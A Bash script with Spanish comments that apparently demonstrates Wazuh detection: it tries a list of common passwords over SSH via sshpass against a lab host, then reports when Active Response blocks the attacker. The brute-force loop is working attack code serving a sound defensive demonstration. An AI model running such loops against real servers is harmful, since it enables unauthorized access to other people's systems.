#!/usr/bin/env bash
# Fuerza bruta SSH muy sencilla: un usuario que no existe y una lista de
# contraseñas típicas. Para en cuanto la víctima deja de responder (bloqueada).

OBJETIVO="${OBJETIVO:-victima}"
USUARIO="${USUARIO:-badguy}"
CONTRASENAS=(123456 password qwerty admin letmein 111111 abc123 iloveyou
             welcome monkey dragon 654321 sunshine master football)

puerto_abierto() { nc -z -w 2 "$OBJETIVO" 22 2>/dev/null; }

echo "Atacante ($(hostname -i)) -> $USUARIO@$OBJETIVO"
echo

if ! puerto_abierto; then
  echo "La víctima no responde: puede que ya estés bloqueado (./demo.sh desbloquear)."
  exit 1
fi

n=0
for pass in "${CONTRASENAS[@]}"; do
  n=$((n + 1))
  if ! puerto_abierto; then
    echo
    echo ">>> ¡BLOQUEADO! La víctima ya no responde tras $((n - 1)) intentos."
    echo ">>> Wazuh detectó la fuerza bruta y Active Response bloqueó esta IP."
    exit 0
  fi
  printf 'Intento %2d: contraseña "%s" ... ' "$n" "$pass"
  if sshpass -p "$pass" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
       -o ConnectTimeout=3 -o PreferredAuthentications=password -o NumberOfPasswordPrompts=1 \
       "$USUARIO@$OBJETIVO" true 2>/dev/null; then
    echo "¡ENTRA!"
  else
    echo "fallo"
  fi
  sleep 1
done

echo
echo "Fin de la lista. Comprobando si llega el bloqueo (hasta 30 s)..."
for _ in $(seq 1 15); do
  if ! puerto_abierto; then
    echo ">>> ¡BLOQUEADO! Wazuh detectó la fuerza bruta y Active Response bloqueó esta IP."
    exit 0
  fi
  sleep 2
done
echo "No se ha bloqueado todavía. Mira las alertas en el dashboard (rule.id:5710 y 5712)."
